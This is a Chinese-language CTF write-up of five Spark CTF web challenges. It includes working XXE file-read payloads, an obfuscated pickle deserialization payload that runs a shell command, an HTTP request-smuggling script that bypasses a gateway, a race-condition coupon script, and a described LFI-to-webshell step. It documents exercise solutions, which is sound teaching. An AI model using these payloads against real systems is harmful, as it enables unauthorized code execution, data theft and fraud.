---
title: "Week 4 · Web"
date: "2026-11-03 23:32:59"
categories:
  - Spark CTF
tags:
  - CTF
  - Writeup
description: "Web 5 题：Moc OS、nostalgia、FLAG 怪盗团·四、空城计、管理员-pro。"
cover: "/img/cover/week4.svg"
---

## Web

### Moc OS
1. 访问链接
   纯前端就是一个壳，和我们要做的没关系（虽然存在本地的XXS），只是可以在前端发现后面端口/public/api/desktop，/public发现后端信息
   ![](/spark-ctf/images/2026-11-03-23-45-02.png)
2. 利用LFI漏洞
   这是这个版本的thinkphp的漏洞，可以用lang包含本地文件来写入webshell，那就直接写入木马
   ![](/spark-ctf/images/2026-11-03-23-54-31.png)
   （url转义太烦了wk）
3. 访问webshell
   ![](/spark-ctf/images/2026-11-04-00-02-31.png)
   成功，flag在环境变量里
   ![](/spark-ctf/images/2026-11-04-00-04-14.png)

### nostalgia
1. 读题
   提供了一个上传文件的功能，那么这里大概率就是解题的关键了。然后发现可以导入xml文件，那就试试xxe。还有一个就是电子书库暴露了线索
   ![](/spark-ctf/images/2026-11-06-00-58-01.png)
   内网出来了
   2，xxe攻击
   导入文件

   ```
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE playlist [
   <!ENTITY xxe SYSTEM "http://0.0.0.0/actuator/env">
   ]>
   <!-- SparkMP3 Playlist -->
   <playlist version="2" generated="2026-10-22T09:00:00Z" device="MP3-P111511">
     <track>
    <title>flag</title>
    <artist>Unknown Artist</artist>
    <album>TF Card</album>
    <path>&xxe;</path>
    <duration>11</duration>
    <bytes>45072</bytes>
     </track>
   </playlist>
   ```
   导入后读取，成功读到环境变量
   ![](/spark-ctf/images/2026-11-06-01-02-47.png)
   里面就有flag

### FLAG 怪盗团·四
1. 读题
   分为两个板块。Format String和Pickle反序列化，也就是两步解决
2. 模板注入
   输入{config.__dict__}即可（因为代码是直接拼接）
   ![](/spark-ctf/images/2026-11-07-00-45-09.png)
   拿到密钥
3. 生成“安全”的反序列化代码
   借助python。需要注意的是要绕过很多禁用词，还必须从builtins里面拿

   ```Python
   import base64
   import pickle

   def build_payload(cmd: str) -> bytes:
    return (
        b"cbuiltins\nglobals\n)R" b"p0\n"                     
        b"cbuiltins\ngetattr\n" b"h\x00" b"S'__getitem__'\n\x86R" b"p1\n" 
        b"S'__builtins__'\n\x85R" b"p2\n"                     
        b"cbuiltins\ngetattr\n" b"h\x02" b"S'__import__'\n\x86R" b"p3\n" 
        b"S'os'\n\x85R" b"p4\n"                     
        b"cbuiltins\ngetattr\n" b"h\x04" b"S'system'\n\x86R" b"p5\n" 
        + b"S'" + cmd.encode() + b"'\n\x85R"                 
        b"."
    )

   CMD = "mkdir -p static && /readflag > static/f.txt"

   def main():
    payload = build_payload(CMD)
    b64 = base64.b64encode(payload).decode()
    print(b64)

   if __name__ == "__main__":
    main()
   ```
   反序列化成功后读取f.txt即可
   ![](/spark-ctf/images/2026-11-07-01-13-38.png)
   逆天flag（）

### 空城计
1. 提示
   提示说要扫目录，那就直接扫
   ![](/spark-ctf/images/2026-11-07-11-51-50.png)
   看到有/swagger
2. 开启debug模式
   直接/debug/start会被网关拦截，那就试试走私。

   ```Python
   import socket, time

   HOST = "example.com"
   PORT = 47917

   def send_raw(raw: bytes, second: bytes = b"") -> bytes:
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.sendall(raw)
    if second:
        time.sleep(0.5)
        s.sendall(second)
    data = b""
    s.settimeout(3)
    while True:
        try:
            chunk = s.recv(65536)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
    s.close()
    return data

   def show(name, data: bytes):
    print("=" * 60)
    print(f"[{name}] 响应字节数: {len(data)}")
    print(data.decode("utf-8", errors="replace")[:3000])

   def smuggle(req_line: str, body: bytes = b"{}", extra_headers: bytes = b"", auth: str = ""):
    extra = b""
    smug_inner = (
        b"0\r\n\r\n"                
        + req_line.encode() + b"\r\n"
        + f"Host: {HOST}:{PORT}\r\n".encode()
        + extra
        + extra_headers
        + b"\r\n"
        + body
    )
    outer = (
        b"POST /api/projects HTTP/1.1\r\n"
        + f"Host: {HOST}:{PORT}\r\n".encode()
        + b"Content-Type: application/json\r\n"
        + f"Content-Length: {len(smug_inner)}\r\n".encode()
        + b"Transfer-Encoding: chunked\r\n"
        + b"\r\n"
        + smug_inner
    )
    second = (
        b"GET /api/projects HTTP/1.1\r\n"  
        + f"Host: {HOST}:{PORT}\r\n".encode()
        + b"Connection: close\r\n\r\n"
    )
    return send_raw(outer, second)

   if __name__ == "__main__":
    show("POST /api/debug/start", smuggle("POST /api/debug/start HTTP/1.1", b"{}"))
   ```
   开启调试模式
   ![](/spark-ctf/images/2026-11-07-12-39-42.png)
   多了一个404应该是我塞了body没写CL的原因
3. 登录
   添加白名单0.0.0.0/0，表示所有的来源.同样的走私方法，换成json即可
   ![](/spark-ctf/images/2026-11-07-12-45-42.png)
   然后用guest/guest登录，进入后台
   ![](/spark-ctf/images/2026-11-07-12-46-37.png)
4. 图片上传读源码
   能上传svg图片，这说明可能可以任意文件读取。读取etc/hostname探测成功，证明可行
   读取环境变量（需要base64编码，否则会解析失败），得知要读router.php
   ![](/spark-ctf/images/2026-11-07-14-35-56.png)
   读完router后读index，读完index后读发现jwt.phpm，然后发现jwtkey位置。这几步上传的文件差不多如下,只需改一下路径就行。

   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/proc/self/environ"> ]>
   <svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><text x="10" y="20">&xxe;</text></svg>
   ```
   获取jwt密钥
   ![](/spark-ctf/images/2026-11-07-14-44-09.png)
5. 密钥签名伪造
   ![](/spark-ctf/images/2026-11-07-14-52-56.png)
   更新金额
   ![](/spark-ctf/images/2026-11-07-14-55-47.png)
   然后就能很愉快地发现被耍了
   ![](/spark-ctf/images/2026-11-07-14-56-34.png)
   但查看页面源码可以发现给了一个文件的地址，读取它，拿到flag
   ![](/spark-ctf/images/2026-11-07-15-00-14.png)

### 还有谁想当管理员-pro
1. 登录并买到源码
   显然一张券是买不到的，请求头里面也没有XFF，不能伪造这个，那么可以试试并发

   ```Python
   import http.client, json, threading

   HOST, PORT = "example.com", 45033
   COOKIE = "session=eyJ1aWQiOjF9.au7MxQ.9BHHGR0-n99f-jwtLRpVDgabR_Y"
   COUPON = "WELCOME900"
   N = 100

   codes = []

   def hit():
    c = http.client.HTTPConnection(HOST, PORT, timeout=15)
    body = json.dumps({"code": COUPON}).encode()
    c.request("POST", "/api/coupon/redeem", body=body,
              headers={"Content-Type": "application/json", "Cookie": COOKIE})
    r = c.getresponse()
    codes.append(r.status)
    r.read()
    c.close()

   ts = [threading.Thread(target=hit) for _ in range(N)]
   for t in ts:
    t.start()
   for t in ts:
    t.join()

   print("200 成功", codes.count(200), "| 409 已用过", codes.count(409))
   ```
   ![](/spark-ctf/images/2026-11-07-15-44-38.png)
   直接拿到6900
   后面审计源码可以发现还是走私漏洞，转发按CL而读取按TE优先。内网请求打往/internal/flag即可
